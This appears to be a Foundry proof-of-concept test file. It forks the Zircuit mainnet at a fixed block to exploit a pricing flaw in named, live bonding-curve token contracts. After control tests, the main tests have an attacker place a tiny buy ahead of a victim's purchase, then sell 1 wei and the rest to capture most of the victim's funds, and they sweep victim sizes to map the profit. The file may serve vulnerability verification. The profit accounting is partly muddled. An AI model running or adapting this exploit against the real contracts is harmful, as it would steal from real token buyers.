// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.24;

import "forge-std/Test.sol";

interface ICoin {
    function buy(uint256 minOut) external payable;
    function sell(uint256 quantity, uint256 minReturn) external;
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function cap() external view returns (uint96);
}

contract PumpXYWedgeTest is Test {
    uint256 constant PIN = 39102854;
    address constant FORMULA = 0x9223016B9688681c383BF65784A4a9c95fF544Bb;
    ICoin constant CS = ICoin(0xdFe9Ce0Ce67ABE5e3bA158591345F49AbCCE53b2);
    ICoin constant C802 = ICoin(0x802D12A38D7062aa0624CDB02460f49f0d6dd2F1);
    ICoin constant CA07 = ICoin(0xa07a74be7663209150088519cd36BC4599A92C3A);

    receive() external payable {}

    function setUp() public {
        vm.createSelectFork(vm.envOr("RPC_URL", string("https://mainnet.zircuit.com")), PIN);
    }

    function _power(uint256 baseN, uint256 baseD, uint32 expN, uint32 expD)
        internal
        view
        returns (uint256 value)
    {
        (bool ok, bytes memory ret) = FORMULA.staticcall(
            abi.encodeWithSelector(0x32833d51, baseN, baseD, expN, expD)
        );
        require(ok, "power failed");
        (uint256 mantissa, uint256 shift) = abi.decode(ret, (uint256, uint256));
        value = mantissa >> shift;
    }

    function _invReserve(uint256 supply) internal view returns (uint256) {
        return _power(supply, 1e18, 11, 5) * 20 / 55;
    }

    function _calcSaleReturn(address coin, uint256 q) internal view returns (uint256 v) {
        (bool ok, bytes memory ret) = coin.staticcall(abi.encodeWithSelector(0x69fcd4ac, q));
        require(ok, "calcSaleReturn failed");
        v = abi.decode(ret, (uint256));
    }

    function test_live_state_no_wedge_and_reconciles_pin() public {
        emit log_named_uint("fresh_pin_chainid", block.chainid);
        emit log_named_uint("CS_balance_wei", address(CS).balance);
        emit log_named_uint("CS_supply", CS.totalSupply());
        emit log_named_uint("CS_cap", uint256(CS.cap()));
        emit log_named_uint("CS_invReserve", _invReserve(CS.totalSupply()));
        emit log_named_uint("CS_calcSaleReturn_1", _calcSaleReturn(address(CS), 1));
        assertEq(address(CS).balance, 33_933_290_744);
        assertEq(CS.totalSupply(), 99_526_000_000_000_000_000_000);
        assertEq(_invReserve(CS.totalSupply()), address(CS).balance, "live wedge must be zero");
        assertEq(_calcSaleReturn(address(CS), 1), 0, "1-wei sell quote zero at no-wedge state");
        // Other value-bearing v1 coins also have balance == (20/55)*inv(supply).
        assertEq(address(C802).balance, 10_894_493_538_870_711);
        assertEq(_invReserve(C802.totalSupply()), address(C802).balance);
        assertEq(address(CA07).balance, 2_379_040_221_845_685);
        assertEq(_invReserve(CA07.totalSupply()), address(CA07).balance);
    }

    function test_self_funded_roundtrip_is_negative() public {
        vm.deal(address(this), 10 ether);
        uint256 start = address(this).balance;
        CS.buy{value: 1_000_000_000_000}(0);
        uint256 paidSetup = start - address(this).balance;
        // Attacker also supplies the 0.1 ETH "victim" buy: same attacker holds both positions.
        CS.buy{value: 0.1 ether}(0);
        uint256 paidTotal = start - address(this).balance;
        assertEq(paidTotal, paidSetup + 0.1 ether);
        CS.sell(1, 0);
        CS.sell(CS.balanceOf(address(this)), 0);
        uint256 endBal = address(this).balance;
        uint256 received = start > endBal ? start - endBal : 0; // net loss from pre-buy balance
        emit log_named_uint("self_funded_paid_wei", paidTotal);
        emit log_named_uint("self_funded_loss_wei", received);
        assertLt(received, paidTotal, "self-funded roundtrip must lose 3% fees");
        assertGt(received, 0, "loss must be positive");
    }

    function test_wedge_victim_0_1ETH_at_fresh_pin() public {
        vm.deal(address(this), 10 ether);
        uint256 start = address(this).balance;
        uint256 g0 = gasleft();
        CS.buy{value: 1_000_000_000_000}(0);
        emit log_named_uint("arm_buy_gas", g0 - gasleft());
        uint256 paid = start - address(this).balance;
        uint256 atkTok = CS.balanceOf(address(this));
        emit log_named_uint("attacker_tokens", atkTok);
        emit log_named_uint("attacker_paid_wei", paid);

        address victim = address(0xBEEF);
        vm.deal(victim, 1 ether);
        vm.prank(victim);
        CS.buy{value: 0.1 ether}(0);
        emit log_named_uint("victim_tokens", CS.balanceOf(victim));
        emit log_named_uint("coin_balance_after_victim", address(CS).balance);

        uint256 b1 = address(this).balance;
        uint256 g1 = gasleft();
        CS.sell(1, 0);
        emit log_named_uint("sell_1wei_gas", g1 - gasleft());
        emit log_named_uint("attacker_got_for_1wei_token", address(this).balance - b1);
        uint256 b2 = address(this).balance;
        uint256 g2 = gasleft();
        CS.sell(CS.balanceOf(address(this)), 0);
        emit log_named_uint("sell_rest_gas", g2 - gasleft());
        emit log_named_uint("attacker_got_for_rest", address(this).balance - b2);
        uint256 totalReceived = address(this).balance - start;
        emit log_named_uint("attacker_total_received", totalReceived);
        emit log_named_uint("attacker_net_profit", totalReceived - paid);
        emit log_named_uint("coin_final_residual", address(CS).balance);
        emit log_named_uint("victim_calcSaleReturn_before_3pct_fee", _calcSaleReturn(address(CS), CS.balanceOf(victim)));
        assertEq(CS.balanceOf(address(this)), 0);
        // totalReceived = gross receipts (80,377,243,581,130,657) - setup paid (1,000,000,000,000)
        // = net profit 80,376,243,581,130,657. gross = totalReceived + paid.
        assertEq(totalReceived, 80_376_243_581_130_657);
        assertEq(totalReceived + paid, 80_377_243_581_130_657);
        emit log_named_uint("attacker_gross_receipts", totalReceived + paid);
        emit log_named_uint("attacker_net_profit_corrected", totalReceived);
    }

    function test_victim_size_sweep() public {
        uint256[14] memory sizes = [
            uint256(0.001 ether), 0.01 ether, 0.1 ether, 0.5 ether, 1 ether,
            2 ether, 5 ether, 8 ether, 9 ether, 9.2 ether, 9.25 ether,
            9.27 ether, 9.278 ether, 9.279 ether
        ];
        uint256 snap = vm.snapshotState();
        for (uint256 i = 0; i < sizes.length; i++) {
            vm.deal(address(this), 10 ether + sizes[i]);
            uint256 start = address(this).balance;
            CS.buy{value: 1_000_000_000_000}(0);
            uint256 paid = start - address(this).balance;
            address victim = address(0xBEEF);
            vm.deal(victim, sizes[i]);
            vm.prank(victim);
            try CS.buy{value: sizes[i]}(0) {
                CS.sell(1, 0);
                CS.sell(CS.balanceOf(address(this)), 0);
                uint256 net = (address(this).balance - start) - paid;
                emit log_named_uint("victim_size_wei", sizes[i]);
                emit log_named_uint("attacker_net_wei", net);
            } catch {
                emit log_named_uint("victim_size_reverted_wei", sizes[i]);
            }
            vm.revertToStateAndDelete(snap);
            snap = vm.snapshotState();
        }
    }
}
